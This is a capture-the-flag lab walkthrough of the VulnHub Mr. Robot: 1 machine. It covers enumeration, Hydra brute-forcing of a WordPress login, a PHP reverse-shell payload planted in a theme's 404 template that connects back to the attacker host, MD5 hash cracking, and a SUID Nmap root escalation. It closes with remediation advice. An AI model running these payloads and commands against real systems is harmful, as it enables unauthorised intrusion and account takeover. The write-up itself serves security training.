# Mr. Robot: 1 — VulnHub Boot2Root

A walkthrough of my practical work on the **Mr. Robot: 1** VulnHub machine. The objective was to retrieve the three challenge flags by moving from network discovery to web enumeration, gaining a shell through WordPress, switching to the `robot` account, and escalating privileges to root.

> **Scope:** This work was performed against my own Mr. Robot: 1 virtual machine in an isolated lab network. Do not use these techniques against systems without explicit authorization.

## Lab details

| Item | Details |
|---|---|
| Platform | VulnHub — Mr. Robot: 1 |
| Target | Mr. Robot: 1 virtual machine |
| Target IP during this run | `172.16.0.21` |
| Attacker IP during this run | `172.16.0.2` |
| Attacker OS | Parrot Linux |
| Main service verified in this run | HTTP (80) |
| Web application | WordPress |
| Initial access | WordPress theme editor to reverse shell as `daemon` |
| Privilege escalation | Root-owned SUID `/usr/local/bin/nmap` |
| Reverse-shell listener port | `4433` |

The IP addresses and listener port above are specific to this run. They may differ if the virtual machines are restarted or connected to another lab network. A separate port-scan screenshot was not saved, so this table lists only the HTTP service verified by the captured web-enumeration evidence.

## 1. Reconnaissance

### 1.1 Discovering hosts on the lab network

I used Nmap host discovery to identify active machines on the isolated `172.16.0.0/24` network:

```bash
nmap -sn -T4 172.16.0.0/24
```

- `nmap` runs the network scanner.
- `-sn` performs host discovery without a port scan.
- `-T4` selects a faster timing template.
- `172.16.0.0/24` specifies the subnet being checked.

The scan identified `172.16.0.21` as the target used in the following steps.

![Target discovery](Screenshots/01-target-discovery.png)

**Evidence note:** I did not save a separate port-scan screenshot for this run. The earlier reference document contains port results from a different IP/run, so I have not copied those results into this walkthrough as if they were verified against this target.

## 2. Web enumeration

### 2.1 Checking the HTTP response and identifying the web server

I checked the HTTP response headers and used WhatWeb to fingerprint the site:

```bash
curl -I http://172.16.0.21
whatweb http://172.16.0.21
```

- `curl -I` sends an HTTP HEAD request and displays response headers without downloading the full page. The `200 OK` response confirmed that the web server was responding.
- `whatweb` identifies technologies and characteristics exposed by a website. The output identified Apache and other web-server details.

![Web enumeration](Screenshots/03-web-enumeration.png)

### 2.2 Discovering paths with DIRB and inspecting robots.txt

I used DIRB to look for common directories and files:

```bash
dirb http://172.16.0.21/
```

DIRB makes requests using entries from a wordlist and reports paths that respond. The saved output includes `/robots.txt`, `/wp-login`, `/wp-admin/`, and other WordPress-related paths.

![DIRB directory enumeration output](Screenshots/04-robots-txt.png)

I then inspected the robots file:

```bash
curl http://172.16.0.21/robots.txt
```

The saved output shows the entries `fsocity.dic` and `key-1-of-3.txt`. A robots.txt file is intended to give crawlers guidance; it is not an access-control mechanism.

![robots.txt entries](Screenshots/05-first-flag.png)

The screenshots confirm that the first flag's filename was discovered through `robots.txt`. They do not show the contents returned by requesting `/key-1-of-3.txt`, so I have not presented the flag value as screenshot-verified evidence.

## 3. WordPress account discovery and access

### 3.1 Identifying a valid username with Burp Suite

I used Burp Suite to inspect the WordPress login request and send it to Intruder.

1. I submitted a test login attempt and captured the POST request to `/wp-login.php`.
2. I sent the request to Intruder and placed the username value in the payload position.
3. I loaded the discovered `fsocity.dic` wordlist and compared the responses.

The response associated with **Elliot** differed from the responses for invalid usernames. In the captured results, the response length for Elliot was different, which provided an indicator that the username existed. This is an example of username enumeration through distinguishable login responses.

![Burp username enumeration](Screenshots/06-burp-username-enumeration.png)

### 3.2 Preparing the password list

I removed duplicate entries from the wordlist:

```bash
sort fsocity.dic | uniq > fsocity2.txt
```

- `sort` sorts the entries. This is important because `uniq` only removes adjacent duplicate lines.
- `uniq` removes repeated adjacent entries.
- `>` redirects the cleaned output into `fsocity2.txt`, creating or overwriting that file.

### 3.3 Testing passwords with Hydra

With the username identified, I used Hydra's HTTP form module against the WordPress login page:

```bash
sudo hydra -vV -l elliot -P fsocity2.txt 172.16.0.21 http-post-form \
  '/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=is incorrect' \
  -o found.txt
```

Command breakdown:

- `sudo` runs Hydra with elevated local privileges.
- `hydra` launches the login-testing tool.
- `-vV` enables verbose output, including individual attempts.
- `-l elliot` sets the username to test.
- `-P fsocity2.txt` supplies the password list.
- `172.16.0.21` is the target host.
- `http-post-form` tells Hydra to submit an HTTP POST login form.
- The form definition specifies the login path, POST parameters, and the failure text used to recognize an unsuccessful login.
- `^USER^` and `^PASS^` are Hydra placeholders for the username and each candidate password.
- `-o found.txt` saves Hydra's output to a file.

Hydra reported one valid password for the identified account. I have intentionally not reproduced the recovered credential in this README.

![Hydra password discovery](Screenshots/07-hydra-password-discovery.png)

### 3.4 Logging into WordPress

I used the recovered credentials to access the WordPress administrative dashboard.

![WordPress admin dashboard](Screenshots/08-wordpress-admin.png)

## 4. Obtaining an initial shell

### 4.1 Setting up the listener

I started a Netcat listener on the attacker machine:

```bash
nc -lnvp 4433
```

- `nc` starts Netcat, a network utility.
- `-l` puts it in listening mode.
- `-n` disables DNS name resolution.
- `-v` enables verbose output.
- `-p 4433` selects local port 4433.

The listener waits for the target to connect back.

![Netcat listener](Screenshots/10-reverse-shell-listener.png)

### 4.2 Editing the WordPress 404 template

From the WordPress dashboard, I opened **Appearance → Theme File Editor** and edited the Twenty Fifteen theme's 404 template (`404.php`). The PHP code used for this lab was:

```php
<?php
exec("/bin/bash -c 'bash -i >& /dev/tcp/172.16.0.2/4433 0>&1'");
?>
```

The code starts Bash and redirects its interactive input and output through a TCP connection to the attacker's address and listening port. When the modified 404 template was requested, the target initiated the connection to my Netcat listener.

![Modified WordPress 404 template](Screenshots/09-wordpress-theme-editor.png)

### 4.3 Confirming the initial shell

The listener received a connection from the target. The resulting shell ran as the web-server account, `daemon`.

![Initial reverse shell](Screenshots/11-initial-shell.png)

The shell was not a fully interactive terminal. This became relevant when I tried to use `su` later.

## 5. Moving from daemon to robot

### 5.1 Inspecting the robot user's files

I changed to `/home/robot` and listed its contents:

```bash
cd /home/robot && ls
```

- `cd /home/robot` changes the current directory.
- `&&` runs the next command only if the directory change succeeds.
- `ls` lists the directory contents.

The directory contained `key-2-of-3.txt` and `password.raw-md5`. The `daemon` account could read the hash file but could not read the second flag directly.

![Files in /home/robot](Screenshots/12-robot-files.png)

### 5.2 Reading and cracking the hash

I displayed the contents of the hash file:

```bash
cat password.raw-md5
```

- `cat` prints a file's contents to the terminal.
- The file contained an MD5 hash associated with the `robot` account.

I submitted the hash to CrackStation, which identified the corresponding password. This worked because the challenge used a weak, unsalted MD5 hash that was present in CrackStation's lookup database. The recovered password is omitted here.

![MD5 hash in password.raw-md5](Screenshots/13-password-hash.png)

![CrackStation result](Screenshots/14-cracked-password.png)

### 5.3 Upgrading the shell and switching users

My first attempt to switch users failed:

```bash
su robot
```

The shell returned:

```text
su: must be run from a terminal
```

This happened because the reverse shell did not have a proper controlling terminal. I used Python's PTY module to spawn Bash through a pseudo-terminal, then tried again:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
su robot
```

- `python` starts the Python interpreter.
- `-c` tells Python to execute the supplied code string.
- `import pty` loads Python's pseudo-terminal module.
- `pty.spawn("/bin/bash")` starts Bash attached to a pseudo-terminal, making interactive programs such as `su` usable in this shell.
- `su robot` requests a switch to the `robot` account. I entered the password recovered from the hash.

The second attempt succeeded and the prompt changed to `robot@linux`.

![PTY upgrade and robot account access](Screenshots/15-import-shell-robot-access.png)

### 5.4 Retrieving the second flag

As `robot`, I changed into the home directory and read the second flag:

```bash
cd /home/robot
ls
cat key-2-of-3.txt
```

- `ls` confirms the flag file is present.
- `cat key-2-of-3.txt` displays its contents.

![Second flag](Screenshots/16-second-flag.png)

## 6. Privilege escalation from robot to root

### 6.1 Checking the SUID permission on Nmap

I checked the permissions and metadata of the Nmap binary:

```bash
ls -l /usr/local/bin/nmap
stat /usr/local/bin/nmap
```

- `ls -l` displays file permissions, ownership, and other details in long format.
- `stat` displays detailed file metadata, including numeric permission information and owner/group.
- The permissions showed `-rwsr-xr-x`. The `s` in the owner's execute position indicates that the SUID bit is set.
- The binary was owned by `root`. When an executable with SUID set is run, its effective user ID is set to the file owner's user ID.

This was the key misconfiguration that made the Nmap privilege-escalation path possible.

![Nmap SUID permissions](Screenshots/17-suid-nmap.png)

### 6.2 Checking sudo permissions

I also checked whether the `robot` account had sudo privileges:

```bash
sudo -l
```

- `sudo -l` lists commands the current user is allowed to run through sudo.
- The target returned that `robot` may not run sudo on the system. Therefore, this account did not have a usable sudo rule for the escalation.

![Sudo permissions check](Screenshots/18-sudo-permissions.png)

### 6.3 Checking the Nmap version and binary type

I checked the version and file type of the Nmap executable:

```bash
/usr/local/bin/nmap --version
file /usr/local/bin/nmap
```

- `--version` displays the installed Nmap version. The output showed **Nmap 3.81**.
- `file` identifies the binary format and characteristics. Its output identified the executable as a SUID ELF 64-bit executable.

The old Nmap version supports the interactive mode used in the next step.

![Nmap version and binary information](Screenshots/19-nmap-version.png)

### 6.4 Spawning a root shell through Nmap

I launched Nmap's interactive mode:

```bash
/usr/local/bin/nmap --interactive
```

At the Nmap prompt, I entered:

```text
!sh
```

- `--interactive` starts the interactive interface available in this older Nmap version.
- `!sh` asks the interactive interface to execute a system shell.
- Because the Nmap executable had SUID set and was owned by root, the spawned shell inherited an effective user ID of 0.

I verified the result rather than relying only on the prompt:

```bash
whoami
id
```

- `whoami` displayed `root`.
- `id` showed `euid=0(root)`, confirming that the shell had root's effective privileges. The real UID remained `1002(robot)`, which is why the output distinguishes the real user from the effective user.

![Nmap interactive mode and root verification](Screenshots/20-root-escalation.png)

### 6.5 Retrieving the final flag

After confirming the effective UID was root, I accessed the root directory and read the final flag:

```bash
cd /root && ls
cat key-3-of-3.txt
```

- `cd /root` changes to root's home directory.
- `&&` runs `ls` only if the directory change succeeds.
- `ls` lists the directory contents.
- `cat key-3-of-3.txt` displays the third flag.

![Final flag](Screenshots/21-final-flag.png)

## 7. Flag summary

| Flag | How it was obtained |
|---|---|
| Key 1 | The `key-1-of-3.txt` path was discovered in `robots.txt`. The saved screenshot shows the filename, not the flag contents. |
| Key 2 | Read the weak MD5 hash, recovered the `robot` password, upgraded the shell to a PTY, switched to `robot`, and read the file. |
| Key 3 | Used the root-owned SUID Nmap binary to spawn a shell with effective UID 0, then read the file in `/root`. |

## 8. Security observations and remediation

| Finding | Defensive recommendation |
|---|---|
| Sensitive file paths disclosed through `robots.txt` | Do not store sensitive files in a public web root. Use actual access controls; robots.txt is not a security boundary. |
| WordPress login responses allowed username enumeration | Use generic authentication errors and apply rate limiting, monitoring, and multi-factor authentication. |
| Password guessing was possible against the WordPress login | Enforce strong unique passwords and suitable login throttling/lockout controls. |
| Theme editor allowed PHP code changes | Disable dashboard file editing with `DISALLOW_FILE_EDIT` and restrict write permissions on application files. |
| A weak MD5 password hash was readable by the web-server account | Store passwords with a modern adaptive password hash such as Argon2id or bcrypt, and restrict access to credential files. |
| Nmap was installed as a root-owned SUID executable | Remove unnecessary SUID permissions and never grant broad elevated privileges to general-purpose utilities. |

## 9. Conclusion

This lab demonstrated how several weaknesses can be chained together: information disclosure, web application enumeration, username and password discovery, unsafe WordPress theme editing, weak password-hash storage, and an over-privileged SUID binary. The final step was confirmed with `id`, which showed an effective UID of 0.

The screenshots in this repository document the commands and results from my run. The older reference walkthrough was used as a guide, but the IP addresses, listener configuration, shell-upgrade sequence, and evidence descriptions here have been adjusted to match my actual screenshots.
